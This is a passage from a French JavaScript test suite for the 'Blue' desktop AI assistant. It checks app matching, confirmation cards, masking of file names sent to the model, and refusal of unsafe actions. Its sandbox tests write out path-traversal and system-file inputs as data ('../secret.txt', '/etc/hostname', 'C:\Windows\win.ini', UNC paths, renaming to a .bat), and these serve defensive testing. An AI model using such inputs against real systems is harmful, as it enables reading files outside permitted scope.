      chk(!urlListe03.some(x => /URL (?:script|vide)/.test(x.nom)) && /catalogue Windows/.test(urlJsLance03.erreur || '')
        && /catalogue Windows/.test(urlVideLance03.erreur || '') && JSON.stringify(avantUrl03) === JSON.stringify(apresUrl03),
        '0A.3c : les .url vides ou avec javascript: sont exclus et refusés sans fausse trace', { urlListe03, urlJsLance03, urlVideLance03, avantUrl03, apresUrl03 });

      const dossierLnk03 = path.join(bureauEssai, 'Dossier.lnk'); fs.mkdirSync(dossierLnk03);
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [{ Name: 'Dossier', Path: dossierLnk03, Target: 'C:\\Apps\\safe.exe' }]);
      const dossierListe03 = await liste03(), avantDossier03 = await journal03(), dossierLance03 = await ouvrir03(idDeChemin03(dossierLnk03), 'Dossier'), apresDossier03 = await journal03();
      chk(dossierListe03.some(x => x.nom === 'Dossier') && /n’est plus un fichier/.test(dossierLance03.erreur || '')
        && JSON.stringify(avantDossier03) === JSON.stringify(apresDossier03),
        '0A.3c : un chemin .lnk qui désigne un dossier est refusé avant l’écriture du journal', { dossierListe03, dossierLance03, avantDossier03, apresDossier03 });

      let sansBureau03 = {};
      try {
        await app.evaluate(({ app }, o) => { global.blueEtat.raccourcisBureau = o.items; global.__getPath03 = app.getPath; global.__bureauEssai03 = process.env.BLUE_BUREAU_BUREAU; global.__public03 = process.env.PUBLIC; app.getPath = n => { if (n === 'desktop') throw new Error('desktop unavailable'); return global.__getPath03.call(app, n); }; delete process.env.BLUE_BUREAU_BUREAU; process.env.PUBLIC = o.noPublic; }, { items: [alpha], noPublic: path.join(tmp, 'inconnu') });
        sansBureau03 = await ouvrir03(ids03.Alpha, 'Alpha');
      } catch (e) { sansBureau03 = { erreur: String(e && e.message || e) }; }
      finally { await app.evaluate(({ app }) => { app.getPath = global.__getPath03; process.env.BLUE_BUREAU_BUREAU = global.__bureauEssai03; process.env.PUBLIC = global.__public03; }).catch(() => {}); }
      chk(/sort du Bureau/.test(sansBureau03.erreur || '') && !/desktop unavailable/.test(sansBureau03.erreur || ''),
        '0A.3b : app.getPath("desktop") qui échoue ne fait pas lever windows:lancerApp', sansBureau03);
      console.log('erreurs :', errs);
      chk(!errs.length, 'aucune erreur de script dans les tests 0A.3', errs);
      console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
      return;
    }
    if (ONLY_0A2) {
      ok = 0; ko = 0;
      console.log('═══ SOUS-LOT 0A.2 : TESTS CIBLÉS DES APPLICATIONS ET RACCOURCIS');
      const W02 = require('../bureau/windows.cjs');
      const catalogue02 = [
        { nom: 'Microsoft Excel', id: 'excel-id' }, { nom: 'Note', id: 'note-id' }, { nom: 'Archives', id: 'archives-id' },
        { nom: 'VLC media player', id: 'vlc-id' }, { nom: 'Spotify - Music and Podcasts', id: 'spotify-id' }, { nom: 'Mail', id: 'mail-id' },
        { nom: 'Client SAP', id: 'sap-id' }, { nom: 'Client SAP Pro', id: 'sap-pro-id' }, { nom: 'Portail SAP', id: 'sap-portal-id' },
        { nom: 'OBS', id: 'obs-short-id' }, { nom: 'OBS Studio', id: 'obs-id' },
        { nom: 'Visual Studio', id: 'vs-id' }, { nom: 'Visual Studio Code', id: 'vscode-id' }, { nom: 'Note Bloc', id: 'note-bloc-id' },
        { nom: 'Portail RH', id: 'rh-id' }, { nom: 'Module BI', id: 'bi-id' }, { nom: '7-Zip', id: 'zip-id' }
      ];
      const casScore02 = [
        ['Excel pour prendre une note', 'Microsoft Excel'],
        ['Ouvre VLC pour prendre une note', 'VLC media player'],
        ['Ouvre Spotify pour consulter mon mail', 'Spotify - Music and Podcasts'],
        ['Ouvre Client SAP pour vérifier mes notes, s’il te plaît', 'Client SAP'],
        ['Ouvre OBS Studio maintenant, s’il te plaît', 'OBS Studio'],
        ['Peux-tu ouvrir le Portail RH pour consulter mon agenda ?', 'Portail RH'],
        ['Lance le Module BI afin de vérifier mes notes, s’il te plaît', 'Module BI'],
        ['Ouvre 7-Zip pour classer mes documents, s’il te plaît', '7-Zip'],
        ['Ouvre Client SAP Pro', 'Client SAP Pro'],
        ['Ouvre OBS Studio', 'OBS Studio'],
        ['Ouvre Visual Studio Code', 'Visual Studio Code'],
        ['Ouvre Note Bloc', 'Note Bloc'],
        ['Pour prendre une note, ouvre OBS', 'OBS'],
        ['Ouvre Visual Studio afin d’ouvrir Note', 'Visual Studio'],
        ['Bonjour Blue peux tu lancer mon application spotify', 'Spotify - Music and Podcasts'],
        ['Bonjour Blue peux tu ouvrir tout de suite mon raccourci nomme ie', 'IE NAVALIS']
      ];
      const catalogueScore02 = catalogue02.concat({ nom: 'IE NAVALIS', id: 'ie-navalis' });
      for (const [phrase, nomAttendu] of casScore02) {
        const trouvee02 = W02.appTrouvee(catalogueScore02, phrase);
        chk(trouvee02 && trouvee02.nom === nomAttendu, '0A.2a : le score choisit « ' + nomAttendu + ' » pour « ' + phrase + ' »', trouvee02);
      }
      const ambigu02 = W02.appTrouvee([{ nom: 'Portail RH', id: 'rh-portail' }, { nom: 'Module RH', id: 'rh-module' }], 'Ouvre RH');
      chk(!ambigu02, '0A.2a : un sigle qui désigne deux applications au même rang reste ambigu', ambigu02);
      const generique02 = W02.appTrouvee([{ nom: 'Portail RH', id: 'rh-portail' }], 'Ouvre le portail');
      chk(!generique02, '0A.2a : un qualificatif générique seul ne désigne pas une application précise', generique02);
      const alias02 = W02.appTrouvee([{ nom: 'IE NAVALIS', id: 'ie-navalis' }], 'IE');
      chk(alias02 && alias02.nom === 'IE NAVALIS', '0A.2a : le sigle entier « IE » retrouve « IE NAVALIS »', alias02);
      await app.evaluate((e, o) => { global.blueEtat.startApps = o.apps; global.blueEtat.raccourcisBureau = [{ Name: 'IE NAVALIS', Path: o.raccourci, Target: 'C:\\Apps\\ie-navalis.exe' }]; }, {
        apps: catalogue02.filter(a => a.nom !== 'IE NAVALIS').map(a => ({ Name: a.nom, AppID: a.id })),
        raccourci: path.join(bureauEssai, 'IE NAVALIS.lnk')
      });
      const derniere02 = () => page.evaluate(() => {
        const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(), c = r && r.querySelector('.blue-carte');
        return { texte: r ? r.textContent || '' : '', carte: c ? c.textContent || '' : '', gestes: r ? [...r.querySelectorAll('.blue-go, .blue-go-l')].map(b => b.textContent.trim()) : [] };
      });
      const ecouterRoutes02 = () => page.evaluate(() => { window.__routes02 = []; document.addEventListener('blue:route', e => window.__routes02.push(e.detail.outil || e.detail.route)); });
      const annuler02 = async () => { const b = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 1800 }).catch(() => null); if (b) await b.evaluate(x => x.click()); await attendre(450); };
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      let r02 = await dire('Ouvre Excel pour prendre une note'); let vue02 = await derniere02();
      chk(/Microsoft Excel/.test(vue02.carte) && !/\bNote\b/.test(vue02.carte), '0A.2a : la recherche Windows choisit Microsoft Excel dans la carte, pas Note', { r02: r02.slice(0, 180), vue02 });
      await annuler02();
      for (const [phrase, nomAttendu] of [
        ['Ouvre VLC pour prendre une note', 'VLC media player'],
        ['Ouvre Spotify pour consulter mon mail', 'Spotify - Music and Podcasts'],
        ['Ouvre Client SAP pour vérifier mes notes, s’il te plaît', 'Client SAP'],
        ['Ouvre OBS Studio maintenant, s’il te plaît', 'OBS Studio'],
        ['Peux-tu ouvrir le Portail RH pour consulter mon agenda ?', 'Portail RH'],
        ['Lance le Module BI afin de vérifier mes notes, s’il te plaît', 'Module BI'],
        ['Ouvre 7-Zip pour classer mes documents, s’il te plaît', '7-Zip'],
        ['Ouvre Client SAP Pro', 'Client SAP Pro'],
        ['Ouvre OBS Studio', 'OBS Studio'],
        ['Ouvre Visual Studio Code', 'Visual Studio Code'],
        ['Ouvre Note Bloc', 'Note Bloc'],
        ['Ouvre Visual Studio afin d’ouvrir Note', 'Visual Studio']
      ]) {
        r02 = await dire(phrase); vue02 = await derniere02();
        chk(vue02.carte.includes(nomAttendu), '0A.2a : le routage Windows choisit « ' + nomAttendu + ' » pour une demande réaliste', { phrase, r02: r02.slice(0, 140), carte: vue02.carte });
        await annuler02();
      }

      r02 = await dire('Trouve le dossier Archives sur mon bureau'); vue02 = await derniere02();
      chk(/Le dossier Bureau/.test(vue02.carte) && /Permettre/.test(vue02.carte) && !/Ouvrir Archives/.test(vue02.carte), '0A.2d : une recherche de dossier sur le Bureau demande la permission au lieu de prendre une application homonyme', { r02: r02.slice(0, 180), vue02 });
      await annuler02();
      const permis02 = await page.evaluate(async () => window.bureau.dossierBureau.permettre());
      await page.reload(); await page.waitForFunction(() => !!window.blue && !!window.bureau, null, { timeout: 10000 }).catch(() => {});
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);

      r02 = await dire('Où est IE NAVALIS ?'); vue02 = await derniere02();
      chk(/IE NAVALIS\.lnk/.test(vue02.texte) && vue02.gestes.some(g => /Ouvrir IE NAVALIS/.test(g)), '0A.2b/d : « Où est IE NAVALIS ? » trouve le raccourci et garde son geste Ouvrir sans préciser application ou Bureau', { r02: r02.slice(0, 180), vue02, permis02 });
      r02 = await dire('Trouve IE NAVALIS sur mon bureau'); vue02 = await derniere02();
      chk(/IE NAVALIS\.lnk/.test(vue02.texte) && vue02.gestes.some(g => /Ouvrir IE NAVALIS/.test(g)), '0A.2b : le résultat de IE NAVALIS.lnk conserve aussi « Ouvrir IE NAVALIS » quand le Bureau est permis', { r02: r02.slice(0, 180), vue02 });
      await page.evaluate(() => { window.__routes02 = []; document.addEventListener('blue:route', e => window.__routes02.push(e.detail.outil || e.detail.route)); });
      r02 = await dire('Ouvre IE NAVALIS'); vue02 = await derniere02();
      chk(/IE NAVALIS/.test(vue02.carte) && /du Bureau/.test(vue02.carte), '0A.2c : la carte d’ouverture annonce « du Bureau » pour le raccourci', { r02: r02.slice(0, 180), vue02 });
      await annuler02();

      reglage({ bureau: true, ia: Object.assign({}, BASE.ia, { dabord: true }) });
      await page.reload(); await page.waitForFunction(() => !!window.blue && !!window.bureau, null, { timeout: 10000 }).catch(() => {});
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      await ecouterRoutes02();
      const avantIA02 = recus.length; reecritChercheIE = false;
      r02 = await dire('Je cherche IE NAVALIS'); vue02 = await derniere02();
      const routes02 = await page.evaluate(() => (window.__routes02 || []).slice(-8));
      chk(reecritChercheIE && recus.length > avantIA02 && /IE NAVALIS\.lnk/.test(vue02.texte) && vue02.gestes.some(g => /Ouvrir IE NAVALIS/.test(g)) && !/Je prends la main sur votre écran/.test(vue02.carte) && routes02.includes('trouver') && !routes02.includes('piloter'), '0A.2d : si l’IA réécrit une recherche couverte par trouver en « Prends la main et cherche… », le pilotage cède au résultat local', { reecritChercheIE, appelsIA: recus.length - avantIA02, r02: r02.slice(0, 180), vue02, routes02 });
      reglage({ ia: Object.assign({}, BASE.ia, { dabord: false }) });
      await page.reload(); await page.waitForFunction(() => !!window.blue && !!window.bureau, null, { timeout: 10000 }).catch(() => {});
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      await ecouterRoutes02();
      r02 = await dire('Prends la main et cherche IE NAVALIS');
      const routesExplicites02 = await page.evaluate(() => (window.__routes02 || []).slice(-8));
      chk(routesExplicites02.includes('piloter'), '0A.2d : une demande explicite « Prends la main… » reste sur le pilotage', { r02: r02.slice(0, 180), routesExplicites02 });
      console.log('erreurs :', errs);
      chk(!errs.length, 'aucune erreur de script dans les tests 0A.2', errs);
      console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
      process.exitCode = ko ? 1 : 0;
      return;
    }
    const f = n => path.join(docs, n);
    let r = await dire('Crée un fichier courses.txt avec du pain');
    chk(/Je crée ce fichier/.test(r) && !fs.existsSync(f('courses.txt')), 'créer : une carte d\'abord, rien n\'est écrit', r);
    r = await confirmer();
    chk(fs.existsSync(f('courses.txt')) && fs.readFileSync(f('courses.txt'), 'utf8') === 'du pain\n' && /C'est fait/.test(r), 'après « Confirmer », le fichier est créé avec son contenu', { r, contenu: fs.existsSync(f('courses.txt')) && fs.readFileSync(f('courses.txt'), 'utf8') });
    r = await dire('Lis courses.txt');
    chk(/du pain/.test(r), 'lire : il dit ce que contient le fichier', r);
    r = await dire('Ajoute du lait à courses.txt'); r = await confirmer();
    chk(fs.readFileSync(f('courses.txt'), 'utf8') === 'du pain\ndu lait\n', 'ajouter une ligne, après sa carte', fs.readFileSync(f('courses.txt'), 'utf8'));
    r = await dire('Remplace pain par riz dans courses.txt'); r = await confirmer();
    const versions = fs.readdirSync(path.join(donnees, 'versions'));
    chk(fs.readFileSync(f('courses.txt'), 'utf8') === 'du riz\ndu lait\n' && versions.length === 2, 'remplacer un mot, et chaque ancienne version est gardée', { contenu: fs.readFileSync(f('courses.txt'), 'utf8'), versions });
    r = await dire('Supprime existant.txt');
    const avantConfirmer = fs.existsSync(f('existant.txt'));
    r = await confirmer();
    chk(avantConfirmer && (!fs.existsSync(f('existant.txt')) && /corbeille/.test(r) || /n'a pas été fait/.test(r) && fs.existsSync(f('existant.txt'))), 'supprimer : à la corbeille après la carte (ou un refus net si le système n\'a pas de corbeille), jamais effacé avant', { avantConfirmer, apres: fs.existsSync(f('existant.txt')), r });
    /* un dossier (le propriétaire, 12/11/2026 : « je lui ai demandé de créer un dossier, il n'a pas pu ») : une carte,
       puis il existe ; dans un dossier nommé aussi ; « Annuler » retire le dernier, vide */
    r = await dire('Crée un dossier Factures 2026');
    const dossierAvant = fs.existsSync(f('Factures 2026'));
    const rDossier = await confirmer();
    r = await dire('Crée le dossier Devis dans « Factures 2026 »'); const rDevis = await confirmer();
    const devisCree = fs.existsSync(path.join(f('Factures 2026'), 'Devis')) && fs.statSync(path.join(f('Factures 2026'), 'Devis')).isDirectory();
    const annuler = await page.waitForSelector('#blueIle [data-annuler]', { timeout: 5000 }).catch(() => null); if (annuler) await annuler.evaluate(b => b.click());
    await page.waitForFunction(() => /Annulé/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 8000 }).catch(() => {});
    chk(!dossierAvant && fs.existsSync(f('Factures 2026')) && fs.statSync(f('Factures 2026')).isDirectory() && /C'est fait : le dossier « Factures 2026 »/.test(rDossier) && devisCree && /dans « Factures 2026 »/.test(rDevis) && !fs.existsSync(path.join(f('Factures 2026'), 'Devis')) && fs.existsSync(f('Factures 2026')),
      'créer un dossier : une carte, puis il existe ; un autre dans un dossier nommé ; « Annuler » retire le dernier créé', { dossierAvant, rDossier, rDevis, devisCree, reste: fs.existsSync(path.join(f('Factures 2026'), 'Devis')) });
    /* le fil lumineux de « il agit » au bord de tout l'écran, pas autour de sa fenêtre (le propriétaire, 12/11/2026 : « les
       voyants ne sont pas à la bordure de l'écran mais à quelques centimètres autour de l'île ») */
    await page.evaluate(() => window.blue.agir('essaie…'));
    const lit = async voulu => { let v = null; for (let n = 0; n < 40; n++) { v = await app.evaluate(({ BrowserWindow, screen }) => { const b = screen.getPrimaryDisplay().workArea, h = BrowserWindow.getAllWindows().find(w => /halo\.html#seul$/.test(w.webContents.getURL())); return { etat: global.blueEtat.halo, visible: !!h && h.isVisible(), plein: !!h && (g => g.x <= b.x + 2 && g.y <= b.y + 2 && g.x + g.width >= b.x + b.width - 2 && g.y + g.height >= b.y + b.height - 2)(h.getBounds()), taille: h ? [h.getBounds(), b] : null, traverse: !!h && !h.isFocusable() }; }); if (v.visible === voulu) break; await attendre(100); } return v; };
    const allume = await lit(true), dedans = await page.evaluate(() => document.querySelector('.blue-halo').classList.contains('on'));
    await page.evaluate(() => window.blue.agir('')); const eteint = await lit(false);
    chk(allume.etat && allume.visible && allume.plein && allume.traverse && !dedans && !eteint.etat && !eteint.visible,
      'quand il agit, le fil lumineux fait le tour de tout l\'écran, au moins sa zone utile (une fenêtre plein écran que les clics traversent), pas celui de sa fenêtre ; il s\'éteint avec l\'action', { allume, dedans, eteint });
    /* sous Windows en plus : l'antislash, un autre lecteur, un partage réseau */
    const win = process.platform === 'win32', secret = path.join(tmp, 'secret.txt');
    const evasions = await page.evaluate(async ({ win, secret }) => {
      const essais = [() => window.bureau.fichiers.lire({ r: 0, p: '../secret.txt' }), () => window.bureau.fichiers.creer(0, '../evade.txt', 'x'), () => window.bureau.fichiers.lire({ r: 3, p: 'courses.txt' }), () => window.bureau.fichiers.ecrire({ r: 0, p: '/etc/hostname' }, 'x'), () => window.bureau.fichiers.lire({ r: 0, p: secret })];
      if (win) essais.push(() => window.bureau.fichiers.lire({ r: 0, p: '..\\secret.txt' }), () => window.bureau.fichiers.lire({ r: 0, p: 'C:\\Windows\\win.ini' }), () => window.bureau.fichiers.lire({ r: 0, p: '\\\\serveur\\partage\\x.txt' }), () => window.bureau.fichiers.creer(0, '..\\evade.txt', 'x'));
      const out = []; for (const e of essais) { try { await e(); out.push('accepté'); } catch (x) { out.push('refusé'); } } return out;
    }, { win, secret });
    chk(evasions.every(x => x === 'refusé') && !fs.existsSync(path.join(tmp, 'evade.txt')), 'un chemin hors du dossier permis est refusé par le processus principal', evasions);

    console.log('═══ LES FICHIERS PROPOSÉS PAR L\'IA (C2)');
    fs.writeFileSync(f('brouillon.txt'), 'texte secret du brouillon\n'); fs.writeFileSync(f('facture-mars-1.txt'), 'montant secret\n'); fs.writeFileSync(f('facture-mars-2.txt'), 'x\n'); fs.writeFileSync(f('garder.txt'), 'à garder\n'); fs.mkdirSync(f('Archives'));
    r = await dire('Peux-tu donner à brouillon.txt le nom final.txt ?');
    const avantRenommer = fs.existsSync(f('brouillon.txt')) && !fs.existsSync(f('final.txt'));
    r = await confirmer();
    chk(avantRenommer && !fs.existsSync(f('brouillon.txt')) && fs.readFileSync(f('final.txt'), 'utf8') === 'texte secret du brouillon\n', 'l\'IA propose de renommer : une carte, puis le fichier est renommé, son contenu intact', { avantRenommer, r });
    r = await dire('Range toutes mes factures dans un nouveau dossier Mars');
    const carteRange = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('.blue-coche')].map(x => x.textContent) : []; });
    r = await confirmer();
    chk(carteRange.length === 2 && carteRange.every(x => /facture-mars/.test(x)) && fs.existsSync(f('Mars/facture-mars-1.txt')) && fs.existsSync(f('Mars/facture-mars-2.txt')) && fs.existsSync(f('garder.txt')), 'ranger par motif : une seule carte avec les deux factures, puis un nouveau dossier qui les reçoit', { carteRange, r });
    r = await dire('Peux-tu mettre courses.txt et final.txt dans Archives ?'); r = await confirmer();
    chk(fs.existsSync(f('Archives/courses.txt')) && fs.existsSync(f('Archives/final.txt')), 'ranger deux fichiers nommés dans un dossier existant, nommé masqué (DOSSIER_1)', { r, archives: fs.readdirSync(f('Archives')) });
    /* une tournure qu'aucune règle du poste ne prend (« peux-tu jeter garder.txt ? » se lit maintenant « jette garder.txt »,
       une carte du poste) : elle part vers le modèle, qui y invente un nom en clair */
    r = await dire('garder.txt ne sert plus, il faudrait le jeter');
    const carteForgee = await page.evaluate(() => !!document.querySelector('#blueIle .blue-rep:last-child .blue-carte'));
    chk(!carteForgee && fs.existsSync(f('garder.txt')), 'un nom de fichier en clair inventé par le modèle est refusé : pas de carte, rien ne bouge', { carteForgee, r });
    /* une tournure libre (le propriétaire, 20/11/2026 : « s'il y a une IA, les phrases doivent marcher peu importe le sens,
       tant que l'idée y est ») : aucune règle ne la lit ; elle part masquée avec ce que Blue fait lui-même (<capacites>),
       le modèle la rend réécrite à la manière des phrases de l'outil, Blue la démasque sur le poste et la repasse par ses
       outils : la carte du courriel, avec le vrai fichier et la vraie adresse ; rien ne s'ouvre avant « Ouvrir » */
    const avantT = recus.length, nCapa = capacitesRecues.length;
    r = await dire('fais passer garder.txt à paul@exemple.fr par mail');
    const tournure = await page.evaluate(() => ({ carte: ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '), pas: [...document.querySelectorAll('#blueIle .blue-act .blue-pas-t')].map(x => x.textContent) }));
    const partiT = recus.slice(avantT).join('\n'), capaT = capacitesRecues.slice(nCapa).join('\n');
    /* ce qui vient de la personne : la demande et les échanges (l'aide de Blue, partie avec, cite paul@exemple.fr en exemple) */
    const personneT = recus.slice(avantT).map(b => { try { const u = (JSON.parse(b).messages || []).filter(x => x.role === 'user').pop().content || ''; return ['demande', 'echanges'].map(k => (new RegExp('<' + k + '>([\\s\\S]*?)</' + k + '>').exec(u) || ['', ''])[1]).join('\n'); } catch (e) { return b; } }).join('\n');
    const condT = { un: recus.length === avantT + 1, masquee: /fais passer FICHIER_1 à COURRIEL_1 par mail/.test(partiT) && !/garder\.txt|paul@/.test(personneT), sansFichier: !/garder\.txt|courses\.txt|brouillon\.txt/.test(capaT),
      phrases: /préparer un courriel avec ses pièces jointes[^\n]*« Envoie notes\.md à paul@exemple\.fr »/.test(capaT.replace(/\\n/g, '\n')), carte: /garder\.txt/.test(tournure.carte) && /paul@exemple\.fr/.test(tournure.carte), compris: tournure.pas.includes('Compris : « Envoie garder.txt à paul@exemple.fr »') };
    chk(Object.values(condT).every(Boolean),
      'une tournure libre : partie masquée avec ce que Blue fait lui-même (ses phrases types, aucun fichier de la personne), réécrite par le modèle, démasquée sur le poste, elle ouvre la carte du courriel avec le vrai fichier et la vraie adresse ; le travail dit ce que Blue a compris', { condT, n: recus.length - avantT, tournure: tournure.carte, capa: (capaT.match(/- préparer un courriel[^\\]*/) || [''])[0].slice(0, 300) });
    await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
    /* (02/12/2026) le trousseau du système ne se lit pas pour une demande de courriel quand Microsoft 365 n'est pas réglé :
       sous macOS, le lire peut ouvrir une fenêtre du système et arrêter Blue tant que personne n'y répond (la CI s'y est
       figée une heure, à cette demande-ci). On compte ici les lectures que le processus principal en fait. */
    const lusAvant = await app.evaluate(({ safeStorage }) => { if (!global.__trousseau) { global.__trousseau = { n: 0 }; const v = safeStorage.isEncryptionAvailable.bind(safeStorage); safeStorage.isEncryptionAvailable = () => { global.__trousseau.n++; return v(); }; } return global.__trousseau.n; });
    r = await dire('Envoie garder.txt à paul@exemple.fr');
    const lusApres = await app.evaluate(() => global.__trousseau.n), etatMS = await page.evaluate(() => window.bureau.microsoft.etat());
    chk(/paul@exemple\.fr/.test(await page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || ''))) && lusApres === lusAvant && etatMS.regle === false && etatMS.garde === false,
      'une demande de courriel ne lit pas le trousseau du système quand Microsoft 365 n\'est pas réglé (sous macOS, cette lecture peut arrêter Blue sur une fenêtre du système)', { lusAvant, lusApres, etatMS });
    await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
    /* une demande réécrite n'ouvre rien d'elle-même : « Va sur YouTube », que la personne n'a pas tapé, passe par une carte */
    const sysT = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
    r = await dire('mets moi youtube stp');
    const carteYT = await page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '));
    const ouvertsT = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sysT);
    chk(/J'ouvre YouTube \?/.test(r) && /YouTube/.test(carteYT) && /Ouvrir/.test(carteYT) && !ouvertsT.length,
      'une demande que l\'IA a réécrite n\'ouvre rien d\'elle-même : « Va sur YouTube » attend sa carte, et rien ne s\'est ouvert', { r, carteYT, ouvertsT });
    await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
    const tout = recus.join('\n');
    chk(cles.length >= 4 && cles.every(c => !c.cle && c.modele === 'llama3.2'), 'l\'IA du poste réglée dans blue.json (Ollama) répond sans clé, et aucune clé ne part', { appels: cles.length, cles: [...new Set(cles.map(c => (c.cle ? 'clé' : 'sans clé') + ' · ' + c.modele))] });
    chk(recus.length >= 4 && !/brouillon|final\.txt|facture-mars|courses\.txt|Archives|texte secret|montant secret/.test(tout) && /FICHIER_1/.test(tout) && /DOSSIER_1/.test(tout), 'le modèle n\'a reçu ni un nom de fichier ou de dossier en clair, ni un contenu : seulement des étiquettes', { appels: recus.length, fuite: (tout.match(/brouillon|final\.txt|facture-mars|courses\.txt|Archives|texte secret|montant secret/g) || []).slice(0, 5) });
    const refus = await page.evaluate(async () => {
      const out = []; const essais = [() => window.bureau.fichiers.renommer({ r: 0, p: 'garder.txt' }, 'lancer.bat'), () => window.bureau.fichiers.renommer({ r: 0, p: 'garder.txt' }, '../dehors.txt'), () => window.bureau.fichiers.deplacer({ r: 0, p: 'garder.txt' }, { r: 0, p: '../dehors' }, true), () => window.bureau.fichiers.deplacer({ r: 0, p: 'garder.txt' }, { r: 0, p: 'Mars' }, false).then(() => window.bureau.fichiers.deplacer({ r: 0, p: 'Mars/garder.txt' }, { r: 0, p: 'Mars' }, false))];
      for (const e of essais) { try { await e(); out.push('accepté'); } catch (x) { out.push('refusé'); } } return out;
    });
    chk(refus[0] === 'refusé' && refus[1] === 'refusé' && refus[2] === 'refusé' && refus[3] === 'refusé' && !fs.existsSync(path.join(tmp, 'dehors')), 'renommer en programme, sortir du dossier permis, écraser : refusés par le processus principal', refus);
    /* deux nombres de part et d'autre d'un point ne sont pas un nom de fichier : une date, une heure, un nombre partent
       tels quels (le modèle recevait FICHIER_3 au lieu de la date) ; un nom, même à l'extension en chiffres, part masqué */
    const demandeDe = b => { try { const m = JSON.parse(b).messages || []; return (/<demande>([\s\S]*?)<\/demande>/.exec((m.filter(x => x.role === 'user').pop() || {}).content || '') || [])[1] || ''; } catch (e) { return ''; } };
    const avantNoms = recus.length;
    r = await dire('Peux-tu envoyer rapport.txt et notes.001 (3.5 Mo) à Paul le 03.11 à 12.30 ?');
    const demandeNoms = recus.length > avantNoms ? demandeDe(recus[recus.length - 1]) : '';
    chk(recus.length === avantNoms + 1 && ['03.11', '12.30', '(3.5 Mo)'].every(x => demandeNoms.includes(x)) && /FICHIER_1 et FICHIER_2/.test(demandeNoms) && !/FICHIER_3/.test(demandeNoms) && !/rapport\.txt|notes\.001/.test(recus.slice(avantNoms).join('\n')),
      'une date (03.11), une heure (12.30) ou un nombre (3.5) ne sont pas des noms de fichiers : ils partent tels quels vers le modèle ; rapport.txt et notes.001 partent masqués', { demande: demandeNoms, appels: recus.length - avantNoms, r });
    r = await dire('Ouvre le rapport du 03.11');
    chk(!/Je ne trouve pas « 03\.11 »/.test(r), 'les règles du poste non plus : « ouvre le rapport du 03.11 » ne cherche pas un fichier « 03.11 »', r);
    /* « Arrêter » pendant un appel au modèle : la page interrompt aussi l'appel dans le processus principal (ia.arreter),
       dont le relais ferme aussitôt la requête au service (elle restait ouverte jusqu'à sa réponse) ; Blue dit « D'accord,
       j'arrête. ». Le faux service tient ouverte une demande qui dit « longuement » */
    tenue = null;
    const nArret = (await reps()).length;
    await page.fill('#blueQ', 'Réfléchis longuement : quelle est la capitale du Chili ?'); await page.press('#blueQ', 'Enter');
    for (let i = 0; i < 100 && !tenue; i++) await attendre(100);
    const arretVu = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="send"]'), a = !!b && b.classList.contains('arret'); if (a) b.click(); return a; });
    const tArret = Date.now();
    for (let i = 0; i < 30 && tenue && !tenue.coupee; i++) await attendre(100);
    /* les phrases seules, sans le bouton « Annuler · N s » qui suit la dernière réponse */
    const phrasesDepuis = n => page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(r => ((r.querySelector('.blue-txt') || {}).textContent || '')), n);
    for (let i = 0; i < 50 && !(await phrasesDepuis(nArret)).length; i++) await attendre(100);
    await attendre(500);
    const apresArret = await phrasesDepuis(nArret), coupee = tenue && tenue.coupee ? tenue.coupee - tArret : null;
    chk(!!tenue && arretVu && coupee !== null && coupee < 1500 && apresArret.join('|') === 'D\'accord, j\'arrête.',
      '« Arrêter » pendant un appel au modèle : il s\'interrompt aussi dans le processus principal, la requête au service fermée aussitôt (moins d\'une seconde et demie), et Blue dit « D\'accord, j\'arrête. »', { recue: !!tenue, arretVu, coupee, apresArret });
    /* le pont lui-même : un appel interrompu par son numéro se règle aussitôt (rien n'attend plus dans la page), sa requête
       fermée ; un numéro inconnu ou mal formé, ou déjà servi, n'interrompt rien */
    tenue = null;
    await page.evaluate(() => { window.reponsePont = null; window.bureau.ia.appeler([{ role: 'user', content: '<demande>Réfléchis longuement</demande>' }], true, 'essai-pont').then(x => { window.reponsePont = x; }, e => { window.reponsePont = { erreur: String(e && e.message || e) }; }); });
    for (let i = 0; i < 100 && !tenue; i++) await attendre(100);
    const tPont = Date.now();
    const pontIA = await page.evaluate(async () => { const b = window.bureau.ia; if (typeof b.arreter !== 'function') return { absent: true }; const inconnu = await b.arreter('inconnu'), mal = await b.arreter({ id: 'essai-pont' }), vu = await b.arreter('essai-pont'), encore = await b.arreter('essai-pont'); return { inconnu, mal, vu, encore }; });
    for (let i = 0; i < 30 && !(await page.evaluate(() => !!window.reponsePont)); i++) await attendre(100);
    const reponsePont = await page.evaluate(() => window.reponsePont), coupeePont = tenue && tenue.coupee ? tenue.coupee - tPont : null;
    chk(!!tenue && pontIA.inconnu === false && pontIA.mal === false && pontIA.vu === true && pontIA.encore === false && !!reponsePont && reponsePont.interrompu === true && coupeePont !== null && coupeePont < 1500,
